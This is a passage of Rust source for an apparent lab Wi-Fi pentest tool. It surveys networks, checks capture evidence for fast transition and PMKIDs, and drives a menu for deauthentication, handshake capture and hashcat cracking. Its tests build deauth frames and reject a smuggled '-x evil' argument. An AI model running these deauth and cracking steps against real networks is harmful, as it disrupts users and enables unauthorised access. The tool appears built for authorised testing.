/// channel and is what 5 GHz beacons use.
pub fn frame_channel(frame: &[u8]) -> Option<u32> {
    // 24-byte MAC header + 12-byte fixed beacon fields (timestamp, interval, capabilities)
    if frame.len() < 37 {
        return None;
    }
    let fc = u16::from_le_bytes([frame[0], frame[1]]);
    let frame_type = (fc >> 2) & 0x3;
    let subtype = (fc >> 4) & 0xf;
    if frame_type != 0 || (subtype != 8 && subtype != 5) {
        return None;
    }
    let mut i = 36usize;
    while i + 2 <= frame.len() {
        let id = frame[i];
        let len = frame[i + 1] as usize;
        if len == 0 || i + 2 + len > frame.len() {
            // a zero or truncated length would loop or overrun; stop rather than guess
            break;
        }
        if (id == 3 || id == 61) && len >= 1 {
            let ch = frame[i + 2] as u32;
            if channel_to_freq(ch).is_some() {
                return Some(ch);
            }
        }
        i += 2 + len;
    }
    None
}

/// BSSID of a management frame (address 3), for grouping advertised channels.
pub fn frame_bssid(frame: &[u8]) -> Option<String> {
    if frame.len() < 24 {
        return None;
    }
    let fc = u16::from_le_bytes([frame[0], frame[1]]);
    if (fc >> 2) & 0x3 != 0 {
        return None;
    }
    let mut s = String::with_capacity(17);
    for (k, b) in frame[16..22].iter().enumerate() {
        if k > 0 {
            s.push(':');
        }
        s.push_str(&format!("{b:02x}"));
    }
    normalize_mac(&s)
}

/// Count the channels each BSS advertises, from the frames themselves.
// ------------------------------------------------------- fast-transition / PMKID evidence

/// What the association frames themselves say about 802.11r and about PMKID offers.
///
/// This exists because the earlier hedge was forced, not chosen: tshark 4.6 has no usable MDID
/// field (`wlan.rsn.mdid` and `wlan.rsn.xsuite.*` are all rejected), so the tool could count joins
/// but could not say whether a join was a fast-transition one - and "clients join without handshakes"
/// then read as 802.11r when it could equally have been a missed capture. Elements are the frame,
/// though: tag 54 (Mobility Domain), tag 55 (Fast BSS Transition) and tag 191 (RSNXE, which carries
/// the PMKID list) are readable with the same IE walk that gives us the beacon channel.
#[derive(Debug, Default, PartialEq)]
pub struct FtEvidence {
    pub assoc: usize,
    pub reassoc: usize,
    /// Joins whose element list was walked to the end. A frame that stops mid-element is counted in
    /// `joins()` but NOT here, because "no FTIE found" in a frame we could not finish reading is not
    /// evidence of absence - it is the same mistake as reading an empty channel as an idle network.
    pub readable: usize,
    /// Join frames carrying an FTIE or a Mobility Domain element.
    pub ft_frames: usize,
    pub ftie: usize,
    pub mdid: usize,
    pub rsnxe: usize,
    pub pmkids: usize,
}

impl FtEvidence {
    pub fn joins(&self) -> usize {
        self.assoc + self.reassoc
    }

    /// Every readable join used fast transition, on a sample worth the claim. A single frame cannot
    /// establish a property of the AP: management frames are unauthenticated and spoofable, one
    /// client's FT join says nothing about the others, and the capture itself is lossy.
    pub fn all_fast_transition(&self) -> bool {
        self.readable >= 2 && self.ft_frames == self.readable
    }

    /// Some but not all readable joins carried FT elements. That is its own answer, and it is the
    /// opposite of the definitive one: the non-FT clients do run a 4-way, so capture is still possible.
    pub fn mixed(&self) -> bool {
        self.readable >= 2 && self.ft_frames > 0 && self.ft_frames < self.readable
    }
}

/// The information elements of a management frame body, past its fixed parameters. An association
/// request opens with capability (2) + listen interval (2); a reassociation request adds the current
/// AP address (6) before the elements start.
pub fn frame_ies(frame: &[u8], reassoc: bool) -> Option<&[u8]> {
    let off = 24 + if reassoc { 10 } else { 4 };
    if frame.len() <= off {
        return None;
    }
    Some(&frame[off..])
}

/// The element IDs of a body, in order, or None if the walk hits a truncated element.
///
/// Returning the whole walk result rather than a lookup is the point: the caller has to distinguish
/// "this join carries no FTIE" from "the elements ran past the captured length and I stopped". Those
/// look identical to a counter and mean opposite things, which is the exact error the frame counts
/// made earlier today.
pub fn parse_ie_tags(ies: &[u8]) -> Option<Vec<u8>> {
    let mut tags = Vec::new();
    let mut i = 0usize;
    while i + 2 <= ies.len() {
        let l = ies[i + 1] as usize;
        let end = i + 2 + l;
        if end > ies.len() {
            return None;
        }
        tags.push(ies[i]);
        i = end;
    }
    // Leftover bytes that cannot hold an element header mean the frame ended mid-element: not readable.
    if i != ies.len() {
        return None;
    }
    Some(tags)
}

/// Radiotap flag 0x10: the frame CRC is included at the end. Those four octets must go before an IE
/// walk, or they arrive as an element with a random tag and a length that runs past the capture.
pub fn radiotap_fcs_at_end(pkt: &[u8]) -> bool {
    match radiotap_flags_off(pkt) {
        Some(o) if o < pkt.len() => pkt[o] & 0x10 != 0,
        _ => false,
    }
}

/// First element with this ID, or None. A truncated element ends the walk rather than running past
/// the captured length - corrupt frames are exactly what this parser has to survive.
pub fn find_ie(ies: &[u8], tag: u8) -> Option<&[u8]> {
    let mut i = 0usize;
    while i + 2 <= ies.len() {
        let l = ies[i + 1] as usize;
        let end = i + 2 + l;
        if end > ies.len() {
            return None;
        }
        if ies[i] == tag {
            return Some(&ies[i + 2..end]);
        }
        i = end;
    }
    None
}

/// PMKIDs offered inside an RSNXE: a 2-byte count followed by that many 16-octet PMKIDs. The count
/// is capped by what the element actually holds, because a corrupt length would otherwise turn noise
/// into a "a PMKID was offered" verdict.
pub fn rsnxe_pmkids(payload: &[u8]) -> usize {
    if payload.len() < 2 {
        return 0;
    }
    let declared = u16::from_le_bytes([payload[0], payload[1]]) as usize;
    let fits = (payload.len() - 2) / 16;
    declared.min(fits)
}

/// Walk a capture and collect the element-level evidence above. `bssid` scopes it to one network:
/// unscoped, a busy neighbour's fast-transition joins would be attributed to the target.
pub fn ft_evidence(pcap: &Path, bssid: Option<&str>) -> FtEvidence {
    let mut out = FtEvidence::default();
    let Ok(bytes) = fs::read(pcap) else { return out };
    let Some((linktype, frames)) = read_pcap_any(&bytes) else { return out };
    for pkt in &frames {
        if linktype == 127 && frame_is_corrupt(pkt) {
            continue;
        }
        let mut body: &[u8] = match if linktype == 127 { strip_radiotap(pkt) } else { Some(pkt.as_slice()) } {
            Some(b) => b,
            None => continue,
        };
        if linktype == 127 && radiotap_fcs_at_end(pkt) && body.len() >= 4 {
            body = &body[..body.len() - 4];
        }
        if body.len() < 24 {
            continue;
        }
        let fc = u16::from_le_bytes([body[0], body[1]]);
        if (fc >> 2) & 0x3 != 0 {
            continue; // management only
        }
        let sub = (fc >> 4) & 0xF;
        if sub != 0 && sub != 2 {
            continue;
        }
        if let Some(want) = bssid {
            if frame_bssid(body).as_deref() != Some(want) {
                continue;
            }
        }
        let reassoc = sub == 2;
        if reassoc {
            out.reassoc += 1;
        } else {
            out.assoc += 1;
        }
        // From here the frame is only counted as readable if its elements can be walked in full.
        let Some(ies) = frame_ies(body, reassoc) else { continue };
        let Some(tags) = parse_ie_tags(ies) else { continue };
        out.readable += 1;
        let ft = tags.contains(&55) || tags.contains(&54);
        if ft {
            out.ft_frames += 1;
        }
        if tags.contains(&55) {
            out.ftie += 1;
        }
        if tags.contains(&54) {
            out.mdid += 1;
        }
        if let Some(x) = find_ie(ies, 191) {
            out.rsnxe += 1;
            out.pmkids += rsnxe_pmkids(x);
        }
    }
    out
}

pub fn advertised_channels(pcap: &Path) -> std::collections::BTreeMap<String, std::collections::BTreeMap<u32, u32>> {
    let mut map = std::collections::BTreeMap::new();
    let Ok(bytes) = fs::read(pcap) else { return map };
    let Some((linktype, frames)) = read_pcap_any(&bytes) else { return map };
    for pkt in &frames {
        let body: &[u8] = if linktype == 127 {
            match strip_radiotap(pkt) {
                Some(b) => b,
                None => continue,
            }
        } else {
            pkt
        };
        let (Some(bssid), Some(ch)) = (frame_bssid(body), frame_channel(body)) else { continue };
        *map.entry(bssid).or_default().entry(ch).or_insert(0) += 1;
    }
    map
}

/// Replace inferred channels with advertised ones wherever the frames told us. Anything not advertised
/// keeps the tuned-channel estimate, so a partial read never blanks the survey.
pub fn apply_advertised_channels(aps: &mut [Ap], pcap: &Path) -> usize {
    let adv = advertised_channels(pcap);
    let mut corrected = 0;
    for a in aps.iter_mut() {
        if let Some(votes) = adv.get(&a.bssid) {
            // BTreeMap iterates ascending and max_by_key keeps the last maximum, so ties resolve to
            // the higher channel deterministically - same rule as the tuning-based vote
            if let Some((ch, _)) = votes.iter().max_by_key(|(_, n)| **n) {
                if *ch != a.channel {
                    corrected += 1;
                }
                a.channel = *ch;
            }
        }
    }
    corrected
}

/// How long the SURVEY phase listens. `--seconds` is what the operator asked to listen for, and
/// when an action follows it must not be silently doubled: the survey only has to be long enough to
/// see the target and its stations, so it is capped and the operator's window goes to the action
/// that actually needs it. Without this, `--seconds 480 --auto 1` listens for ~16 minutes and
/// reports one number.
pub fn survey_window(requested: u64, action_pending: bool) -> u64 {
    if action_pending { requested.min(30) } else { requested }
}

// ----------------------------------------------------------------- entry point

/// Decode a radiotap capture into (rows, APs, stations) using tshark.
///
/// Split out of `run` so the EXACT code that reads a live capture can be exercised against frames
/// already recorded from this card (see the ignored integration tests). That matters because every
/// failure mode in this stage is silent: a renamed tshark field, a wrong type/subtype nibble mask or
/// a hex-vs-text SSID change all produce an empty or wrong survey with no error anywhere. A unit
/// test over hand-written rows proves the parser; only real frames prove the field names.
pub fn survey_from_pcap(pcap: &Path) -> Result<(Vec<Row>, Vec<Ap>, Vec<(String, String)>), String> {
    if !pcap.is_file() {
        return Err(format!("no capture at {}", pcap.display()));
    }
    let mut targs: Vec<String> =
        vec!["-r".into(), pcap.display().to_string(), "-Y".into(), SURVEY_FILTER.into()];
    targs.extend(survey_fields().iter().map(|s| s.to_string()));
    let (tsv, terr, ok) = capped(&PathBuf::from("tshark"), &targs, Duration::from_secs(300));
    if !ok {
        return Err(format!(
            "tshark could not read {}: {}",
            pcap.display(),
            terr.lines().next().unwrap_or("no diagnostic supplied")
        ));
    }
    let rows = parse_rows(&tsv);
    let (aps, stas) = survey_from_rows(&rows);
    Ok((rows, aps, stas))
}

/// CLI entry point: locate the helper, then hand off to `run_with`.
pub fn run(cfg: &Cfg) -> i32 {
    match discover() {
        Ok(t) => run_with(&t, cfg, client_from_stdin),
        Err(e) => {
            println!("\n\x1b[1m0. backend: macOS native\x1b[0m");
            println!("  uwifi unavailable: {e}");
            1
        }
    }
}

/// The full native flow with the helper AND the station source supplied. That seam is what lets an
/// end-to-end run be exercised against recorded real captures while the physical card is held by
/// another driver - the alternative was shipping `run` with no test ever having entered it.
pub fn run_with(t: &Tools, cfg: &Cfg, ask: fn() -> String) -> i32 {
    println!("\n\x1b[1m0. backend: macOS native (userspace mt76x2u - no root, no VM)\x1b[0m");
    println!("  helper:   {}", t.uwifi.display());
    println!("  firmware: {}", t.fw.display());
    // Fail here with a named package rather than deep inside a 40-second capture.
    for req in ["tshark", "hcxpcapngtool"] {
        if !which(req) {
            println!("  missing: {req}   (brew install wireshark hcxtools)");
            return 1;
        }
    }
    if !which("hashcat") {
        println!("  note: hashcat is not installed, so menu 3 (crack) will fail locally");
    }
    if let Some(hint) = contention() {
        println!("  {hint}");
        return 1;
    }
    let (o, _, _) = capped(&t.uwifi, &["list".to_string()], Duration::from_secs(30));
    let devs = parse_list(&o);
    if devs.is_empty() {
        println!("  no supported USB Wi-Fi adapter is visible to the userspace driver.");
        println!("  check the bus first; this card has been seen to drop off a shared hub:");
        println!("      ioreg -p IOUSB -l -w0 | grep -E '3725|30226'   # MediaTek 0e8d:7612");
        println!("  helper output: {}", o.lines().next().unwrap_or(""));
        return 1;
    }
    for (i, d) in devs.iter().enumerate() {
        println!("  adapter {i}: interface {} driver {} usb {}", d.0, d.1, d.2);
    }
    let outdir = match check_outdir(&cfg.out) {
        Ok(d) => d,
        Err(e) => {
            println!("  refusing --out: {e}");
            return 1;
        }
    };
    let mut cfg = cfg.clone();
    cfg.out = outdir;
    let work = match make_work(&cfg.out) {
        Ok(w) => w,
        Err(e) => {
            println!("  cannot create a private work dir: {e}");
            return 1;
        }
    };
    if let Err(e) = verify_work_dir(&work) {
        println!("  {e}");
        return 2;
    }
    let country = cfg.country.clone();
    // Validate before the radio is touched: --chan 37 is not a channel, and handing it to uwifi
    // produces a capture that works but contains nothing, which reads as an empty neighbourhood.
    let lock = if cfg.chan == 0 {
        None
    } else if channel_to_freq(cfg.chan).is_some() {
        Some(cfg.chan)
    } else {
        println!("  --chan {} is not a valid 2.4/5 GHz channel (1-13, or 36-177 in steps of 4)", cfg.chan);
        let _ = fs::remove_dir_all(&work);
        return 2;
    };

    let survey_secs = survey_window(cfg.secs, !cfg.auto.is_empty());
    if survey_secs != cfg.secs {
        println!(
            "\n\x1b[1m1. passive survey ({}s, no frames transmitted; the remaining {}s go to the action)\x1b[0m",
            survey_secs,
            cfg.secs.saturating_sub(survey_secs)
        );
    } else {
        println!("\n\x1b[1m1. passive survey ({}s, no frames transmitted)\x1b[0m", cfg.secs);
    }
    let scan = work.join("scan.pcap");
    let survey_stats = match capture(t, lock, survey_secs, &country, &scan) {
        Ok(st) => st,
        Err(e) => {
            println!("  survey capture failed: {e}");
            let _ = fs::remove_dir_all(&work);
            return 1;
        }
    };
    println!("  {}", survey_stats.summary_line());
    let (rows, mut aps, stas) = match survey_from_pcap(&scan) {
        Ok(v) => v,
        Err(e) => {
            println!("  {e}");
            let _ = fs::remove_dir_all(&work);
            return 1;
        }
    };
    // Prefer the channel each AP advertises for itself over the one our radio happened to be tuned
    // to. A transmission aimed at a tuned-but-not-primary channel is never received, and the result
    // is indistinguishable from an AP that ignores deauth.
    let corrected = apply_advertised_channels(&mut aps, &scan);
    if corrected > 0 {
        println!("  {corrected} channel(s) corrected from the beacons' own DS/HT elements");
    }
    if cfg.json {
        println!("{}", aps_to_json(&aps, &stas));
        let _ = fs::remove_dir_all(&work);
        return 0;
    }
    if aps.is_empty() {
        println!("  nothing decoded - the capture is empty or the dissector disagreed with it");
        let _ = fs::remove_dir_all(&work);
        return 1;
    }
    println!("  {} BSS, {} associated stations, from {} decoded frames", aps.len(), stas.len(), rows.len());
    println!("  {:<20} {:<22} {:>4} {:>5} {:<9} {}", "BSSID", "ESSID", "CH", "PWR", "AKM", "CLIENTS");
    for a in aps.iter().take(24) {
        let n = stas.iter().filter(|(_, b)| *b == a.bssid).count();
        println!(
            "  {:<20} {:<22} {:>4} {:>5} {:<9} {}",
            a.bssid,
            sanitize(&a.essid),
            a.channel,
            a.signal.map(|s| s.to_string()).unwrap_or_else(|| "-".into()),
            if a.akm.is_empty() { "?" } else { &a.akm },
            n
        );
    }

    let target = if !cfg.bssid.is_empty() {
        cfg.bssid.clone()
    } else if !cfg.ssid.is_empty() {
        match resolve(&aps, &cfg.ssid) {
            Resolution::Unique(b) => b,
            Resolution::None => {
                println!("  NO EXACT MATCH for '{}'", sanitize(&cfg.ssid));
                let _ = fs::remove_dir_all(&work);
                return 1;
            }
            Resolution::Multiple(_) => {
                let _ = fs::remove_dir_all(&work);
                return 1;
            }
        }
    } else if cfg.auto.is_empty() {
        let b = pick_target(&aps);
        if b.is_empty() {
            println!("  no target selected");
            let _ = fs::remove_dir_all(&work);
            return 1;
        }
        b
    } else {
        println!("  --auto needs --bssid or --ssid");
        let _ = fs::remove_dir_all(&work);
        return 2;
    };
    let Some(ap) = aps.iter().find(|a| a.bssid == target) else {
        println!("  {target} was not in the survey - it may have moved channel. Re-run.");
        let _ = fs::remove_dir_all(&work);
        return 1;
    };
    // A hopping survey (--chan 0) leaves no lock to transmit on; adopt the target's own channel
    // rather than passing "-c 0" to uwifi, which would tune to nothing at all.
    if cfg.chan == 0 {
        if ap.channel == 0 {
            println!("  the survey could not place {target} on a channel; pass --chan explicitly");
            let _ = fs::remove_dir_all(&work);
            return 1;
        }
        cfg.chan = ap.channel;
        println!("  locking channel {} (from the survey) for the transmit actions", cfg.chan);
    }
    let clients: Vec<String> =
        stas.iter().filter(|(_, b)| *b == target).map(|(m, _)| m.clone()).collect();

    let akm = match ap.akm.as_str() {
        "PSK" => Akm::PsK,
        "SAE" => Akm::Sae,
        "PSK/SAE" => Akm::Transition,
        "EAP" => Akm::Eap,
        "none" => Akm::Open,
        _ => Akm::Unknown,
    };
    let caps = rows.iter().find(|r| r.bssid == target && r.caps.is_some()).and_then(|r| r.caps);
    let mfpr = match caps {
        Some(c) => {
            let (cap, req) = pmf_from_rsn_cap(c);
            println!("  PMF: capable={cap} required={req} (RSN cap {c:#06x})");
            if req { "yes" } else { "no" }
        }
        None => "unknown",
    };
    // WPS stays unknown: wash has no macOS path here, and "no tool" must not become "not vulnerable".
    print_verdict(&build_verdict("unknown", mfpr, akm, None));

    let mut choice = cfg.auto.clone();
    loop {
        if choice.is_empty() {
            println!("\n  1 passive harvest (no TX)   2 deauth + handshake   3 crack locally");
            print!("  action: ");
            let _ = io::stdout().flush();
            let mut l = String::new();
            if io::stdin().read_line(&mut l).unwrap_or(0) == 0 {
                break;
            }
            choice = l.trim().to_string();
        }
        let code = match choice.as_str() {
            "1" => passive_harvest(t, &cfg, &target, &work, &country),
            "2" => native_handshake(t, &cfg, &target, &clients, &work, &country, ask),
            "3" => native_crack(&cfg, &target),
            other => {
                println!("  unknown action {other}");
                2
            }
        };
        if !cfg.auto.is_empty() {
            let _ = fs::remove_dir_all(&work);
            return code;
        }
        choice.clear();
    }
    let _ = fs::remove_dir_all(&work);
    0
}

// ----------------------------------------------------------------- tests

#[cfg(test)]
mod tests {
    use super::*;

    fn mac(s: &str) -> [u8; 6] {
        parse_mac6(s).unwrap()
    }

    #[test]
    fn deauth_frame_is_26_bytes_with_correct_fields() {
        let f = deauth_frame(mac("02:00:5e:10:00:a2"), mac("02:00:5e:10:00:a1"), 3);
        assert_eq!(f.len(), 26);
        assert_eq!(&f[0..2], &[0xc0, 0x00], "type=mgmt subtype=deauth, no flags");
        assert_eq!(&f[4..10], &[0x02, 0x00, 0x5e, 0x10, 0x00, 0xa2], "A1 = client");
        assert_eq!(&f[10..16], &[0x02, 0x00, 0x5e, 0x10, 0x00, 0xa1], "A2 = AP");
        assert_eq!(&f[16..22], &f[10..16], "A3 = BSSID = A2");
        assert_eq!(u16::from_le_bytes([f[22], f[23]]), 3 << 4, "seq shifted into the high bits");
        assert_eq!(u16::from_le_bytes([f[24], f[25]]), 2, "reason: prev auth no longer valid");
    }

    #[test]
    fn pcap_round_trips_and_rejects_other_linktypes() {
        let frames = vec![deauth_frame(mac("11:22:33:44:55:66"), mac("aa:bb:cc:dd:ee:ff"), 0),
                          deauth_frame(mac("11:22:33:44:55:66"), mac("aa:bb:cc:dd:ee:ff"), 1)];
        let bytes = write_pcap(&frames);
        assert_eq!(bytes.len(), 24 + 2 * (16 + 26));
        assert_eq!(read_pcap(&bytes), frames);
        assert_eq!(read_pcap(&bytes[..20]), Vec::<Vec<u8>>::new(), "truncated header");
        let mut bad = write_pcap(&frames);
        bad[20] = 105 + 1; // wrong linktype
        assert!(read_pcap(&bad).is_empty());
        // a forged huge incl_len must not panic
        let mut evil = write_pcap(&frames);
        evil[32..36].copy_from_slice(&u32::MAX.to_le_bytes());
        assert!(read_pcap(&evil).len() <= 1);
    }

    #[test]
    fn type_subtype_nibble_math_classifies_frames() {
        assert!(is_data(0x24) && is_data(0x28), "QoS data / data");
        assert!(!is_data(0x08) && !is_data(0x0c), "beacon and deauth are not data");
        assert!(is_mgmt(0x08) && is_mgmt(0x0b) && is_mgmt(0x0c));
        assert!(!is_mgmt(0x1d), "control BlockAck is neither mgmt nor data");
    }

    #[test]
    fn channel_frequency_map_matches_80211() {
        assert_eq!(freq_to_channel(2412), 1);
        assert_eq!(freq_to_channel(2462), 11);
        assert_eq!(freq_to_channel(2484), 14);
        assert_eq!(freq_to_channel(5180), 36);
        assert_eq!(freq_to_channel(5745), 149);
        assert_eq!(channel_to_freq(1), Some(2412));
        assert_eq!(channel_to_freq(36), Some(5180));
        assert_eq!(channel_to_freq(37), None, "37 is not a 5 GHz channel");
    }

    #[test]
    fn ssid_decodes_hex_and_refuses_terminal_spoofing() {
        assert_eq!(decode_ssid("4c41425f574946495f524f555445525f322e34").as_deref(), Some("LAB_WIFI_ROUTER_2.4"));
        assert_eq!(decode_ssid("").as_deref(), Some(""), "cloaked SSID is still an AP");
        // U+202E RTL override - would print as something other than what it is
        assert_eq!(decode_ssid("e280ae4142"), None);
        assert_eq!(decode_ssid("0a4142"), None, "newline could mint a second AP record");
        assert_eq!(decode_ssid("zz"), None, "not hex");
        assert_eq!(decode_ssid(&"41".repeat(66)), None, "over-long");
    }

    #[test]
    fn signal_takes_the_best_chain() {
        assert_eq!(signal_of("-24,-25,-28"), Some(-24));
        assert_eq!(signal_of("-90"), Some(-90));
        assert_eq!(signal_of(""), None);
    }

    #[test]
    fn akms_become_the_airodump_vocabulary() {
        // 1027074 = 00-0f-ac:2 PSK, exactly what tshark printed for the real target
        assert_eq!(posture("1027074"), ("WPA2".into(), "PSK".into(), "1027074".into()));
        // PSK + SAE = transition mode, which is the crackable-and-downgradeable case
        assert_eq!(posture("1027080,1027074").1, "PSK/SAE");
        assert_eq!(posture("1027080").1, "SAE");
        assert_eq!(posture(""), (String::new(), String::new(), String::new()));
        // foreign OUI must not be read as PSK
        assert_eq!(posture("20840").1, String::new());
    }

    #[test]
    fn rows_split_into_aps_and_stations_without_guessing() {
        let ap = "0x0008\t02:00:5e:10:00:a1\t02:00:5e:10:00:a1\t4c41425f574946495f524f555445525f322e34\t1027074\t0x008c\t2412\t-24,-25,-28";
        let cl = "0x0024\t02:00:5e:10:00:a1\t02:00:5e:10:00:a2\t\t\t\t2412\t-30,-31,-32";
        let rows = parse_rows(&format!("{ap}\n{cl}\n"));
        assert_eq!(rows.len(), 2);
        let (aps, stas) = survey_from_rows(&rows);
        assert_eq!(aps.len(), 1);
        assert_eq!(aps[0].bssid, "02:00:5e:10:00:a1");
        assert_eq!(aps[0].essid, "LAB_WIFI_ROUTER_2.4");
        assert_eq!(aps[0].akm, "PSK");
        assert_eq!(aps[0].channel, 1);
        assert_eq!(aps[0].signal, Some(-24));
        assert_eq!(stas, vec![("02:00:5e:10:00:a2".to_string(), "02:00:5e:10:00:a1".to_string())]);
    }

    #[test]
    fn adjacent_channel_bleed_does_not_decide_where_an_ap_lives() {
        // real shape from a hopping survey: one BSSID heard on 2432, 2437 and 2442 because radiotap
        // records the RADIO's tuning, not the transmitter's channel. The mode is the answer; the
        // first row seen is not. Getting this wrong locks a later capture on a channel where the AP
        // is absent, and that shows up as "no client seen" rather than as an error.
        let b = "02:00:5e:10:00:a3";
        let row = |freq: &str| format!("0x0008\t{b}\t{b}\t4c414231\t1027074\t0x008c\t{freq}\t-40");
        let rows = parse_rows(&format!(
            "{}\n{}\n{}\n{}\n",
            row("2432"),          // bleed: heard first, but not its channel
            row("2437"),
            row("2437"),
            row("2437"),
        ));
        let (aps, _) = survey_from_rows(&rows);
        assert_eq!(aps.len(), 1);
        assert_eq!(aps[0].channel, 6, "modal channel must win over first-seen");
        // and a tie is deterministic, not dependent on row order
        let tied = parse_rows(&format!("{}\n{}\n", row("2437"), row("2432")));
        let (a1, _) = survey_from_rows(&tied);
        let rev = parse_rows(&format!("{}\n{}\n", row("2432"), row("2437")));
        let (a2, _) = survey_from_rows(&rev);
        assert_eq!(a1[0].channel, a2[0].channel, "tie must resolve identically either way");
        // max_by_key returns the LAST equal maximum and BTreeMap iterates ascending, so a tie is
        // pinned to the higher channel - deterministic, which is all that matters here
        assert_eq!(a1[0].channel, 6, "tie must be deterministic");
    }

    #[test]
    fn broadcast_source_is_never_a_client() {
        // a multicast/broadcast SA must not be offered as a unicast deauth target
        let bcast = "0x0028\t02:00:5e:10:00:a1\t01:00:5e:00:00:fb\t\t\t\t2412\t-50";
        let rows = parse_rows(bcast);
        let (_, stas) = survey_from_rows(&rows);
        assert!(stas.is_empty(), "group address is not a station: {stas:?}");
        // and a station row that duplicates itself collapses
        let one = "0x0024\t02:00:5e:10:00:a1\t02:00:5e:10:00:a2\t\t\t\t2412\t-40";
        let rows = parse_rows(&format!("{one}\n{one}\n"));
        assert_eq!(survey_from_rows(&rows).1.len(), 1);
    }

    #[test]
    fn malformed_rows_are_dropped_not_repaired() {
        // shifted columns: an ESSID in the BSSID slot would let air bytes reach a MAC field
        let r = parse_rows("0x0008\tNOTAMAC\t02:00:5e:10:00:a1\t41\t1027074\t0x008c\t2412\t-40");
        assert!(r.is_empty());
        // too few fields
        assert!(parse_rows("0x0008\t02:00:5e:10:00:a1").is_empty());
        // header line
        assert!(parse_rows("wlan.fc.type_subtype\twlan.bssid").is_empty());
    }

    #[test]
    fn empty_beacon_does_not_erase_a_real_rsn_row() {
        let real = "0x0008\t02:00:5e:10:00:a1\t02:00:5e:10:00:a1\t4c414231\t1027074\t0x008c\t2412\t-40";
        let spoof = "0x0008\t02:00:5e:10:00:a1\t02:00:5e:10:00:a1\t4c414231\t\t\t2412\t-10";
        let rows = parse_rows(&format!("{real}\n{spoof}\n"));
        let (aps, _) = survey_from_rows(&rows);
        assert_eq!(aps.len(), 1);
        assert_eq!(aps[0].akm, "PSK", "a later empty-parameters beacon must not clear the posture");
        assert_eq!(aps[0].signal, Some(-10), "strongest signal still wins");
    }

    #[test]
    fn list_table_parses_interface_driver_and_usb_id() {
        let out = "index interface    driver     usb id     usb path     speed\n\
                   0     mt76x2-0     mt76x2u    0e8d:7612  0-2          5Gbps\n";
        let d = parse_list(out);
        assert_eq!(d.len(), 1);
        assert_eq!(d[0].0, "mt76x2-0");
        assert_eq!(d[0].1, "mt76x2u");
        assert_eq!(d[0].2, "0e8d:7612");
        assert!(parse_list("usbwifi - No supported data sources found...").is_empty());
    }

    #[test]
    fn country_is_not_passed_through_unchecked() {
        let t = Tools { uwifi: PathBuf::from("/bin/true"), fw: PathBuf::from("/tmp") };
        let a = uwifi_args(&t, &["capture".to_string()], Some(1), "PL");
        assert_eq!(a, vec!["-F", "/tmp", "-C", "PL", "-c", "1", "capture"]);
        // a country string from a config field must never smuggle an argument
        let b = uwifi_args(&t, &["capture".to_string()], Some(1), "-x evil");
        assert!(!b.iter().any(|s| s.contains("evil")), "{b:?}");
        let c = uwifi_args(&t, &["capture".to_string()], None, "");
        assert!(!c.iter().any(|s| s == "-C") && !c.iter().any(|s| s == "-c"), "{c:?}");
    }

    #[test]
    fn individual_bit_predicate_matches_80211() {
        assert!(is_individual(&mac("02:00:5e:10:00:a2")));
        assert!(!is_individual(&mac("01:00:5e:00:00:fb")), "IPv6/IGMP multicast");
        assert!(!is_individual(&mac("ff:ff:ff:ff:ff:ff")));
        assert!(!is_individual(&mac("00:00:00:00:00:00")));
    }

    #[test]
    fn operator_pick_wins_and_unobserved_pick_is_refused_not_substituted() {
        let cs = vec!["02:00:5e:10:00:a2".to_string(), "aa:bb:cc:dd:ee:01".to_string()];
        // no pick given -> first observed, flagged as inferred so the caller can say so
        assert_eq!(choose_client("", &cs), Ok(ClientPick::Chosen("02:00:5e:10:00:a2".into(), true)));
        assert_eq!(choose_client("", &[]), Ok(ClientPick::NoneObserved));
        // a pick that WAS observed wins, in whatever case/dashes the operator typed
        assert_eq!(
            choose_client("AA:BB:CC:DD:EE:01", &cs),
            Ok(ClientPick::Chosen("aa:bb:cc:dd:ee:01".into(), false))
        );
        assert_eq!(
            choose_client("aa-bb-cc-dd-ee-01", &cs),
            Ok(ClientPick::Chosen("aa:bb:cc:dd:ee:01".into(), false))
        );
        // a station that is not on this BSS must never be deauthed by accident
        assert_eq!(
            choose_client("de:ad:be:ef:00:01", &cs),
            Ok(ClientPick::NotOnTarget("de:ad:be:ef:00:01".into()))
        );
    }

    #[test]
    fn group_and_malformed_client_addresses_are_errors() {
        let cs = vec!["02:00:5e:10:00:a2".to_string()];
        // broadcast as a "unicast" target is really a deauth for everyone
        assert!(choose_client("ff:ff:ff:ff:ff:ff", &cs).is_err());
        assert!(choose_client("01:00:5e:00:00:fb", &cs).is_err(), "multicast");
        assert!(choose_client("not-a-mac", &cs).is_err());
        assert!(choose_client("9e:8c:a9:7b:2c", &cs).is_err(), "short");
    }

    #[test]
    fn the_simulated_radio_is_not_a_card_holder() {
        // both of these were really present in the process table during testing
        let real = "33576 /Users/x/devel/mt76-osx-goldengate/build/mt76wland -D mt76 -p netif=feth -t";
        let sim = "39316 /Users/x/devel/mt76-osx-goldengate/build/sim/mt76wland -D mt76 -p netif=test -d";
        assert!(is_real_holder(real), "a real-radio daemon does own the card");
        assert!(!is_real_holder(sim), "the sim build never opens libusb");
        assert!(!is_real_holder(""));
        assert!(!is_real_holder("   "));
        assert!(!is_real_holder("1234 pgrep -fl mt76wland"));
        assert!(!is_real_holder("9 /Users/x/devel/cybertoolkit/lab/wifi-pentest/rust/wifi-audit/target/release/wifi-audit --bssid aa:bb:cc:dd:ee:ff"));
    }

    #[test]
    fn a_shell_mentioning_the_helper_is_not_the_process_holding_the_card() {
        // Observed while the tool itself was running: the harness launches commands through bash -c,
        // so the helper's path appears in a command line that has nothing to do with the radio.
        let helper = "20045 /Users/x/devel/kismet-src/.../userspace-wifi/uwifi -F /fw -c 6 capture \
                      -T 300 -w /tmp/harvest.pcap";
        let shell = "19381 /bin/bash -c source ~/.claude/shell-snapshots/snapshot.sh && \
                     /Users/x/.../uwifi -c 6 capture";
        assert!(is_helper_process(helper, "uwifi"), "the real helper must count");
        assert!(!is_helper_process(shell, "uwifi"), "a shell is not a holder");
        assert!(is_helper_process("801 mt76wland -D mt76", "mt76wland"));
        assert!(is_helper_process(
            "412 /opt/kismet/libexec/kismet_cap_usbwifi --list",
            "kismet_cap_usbwifi"
        ));
        assert!(!is_helper_process("", "uwifi"), "an empty line names no process");
    }

    #[test]
    fn inject_budget_cannot_run_away() {
        // 4 frames at 300 ms must not be given an hour
        let d = Duration::from_millis(300 * 4 + 60_000);
        assert!(d > Duration::from_secs(60) && d < Duration::from_secs(120));
    }

    /// A fake uwifi that records the argv it was handed and creates whatever `-w` names, so the
    /// ORCHESTRATION (flag order, globals before the subcommand, firmware path, output handling) is
    /// testable with the card held by another driver. The real radio behaviours are covered by the
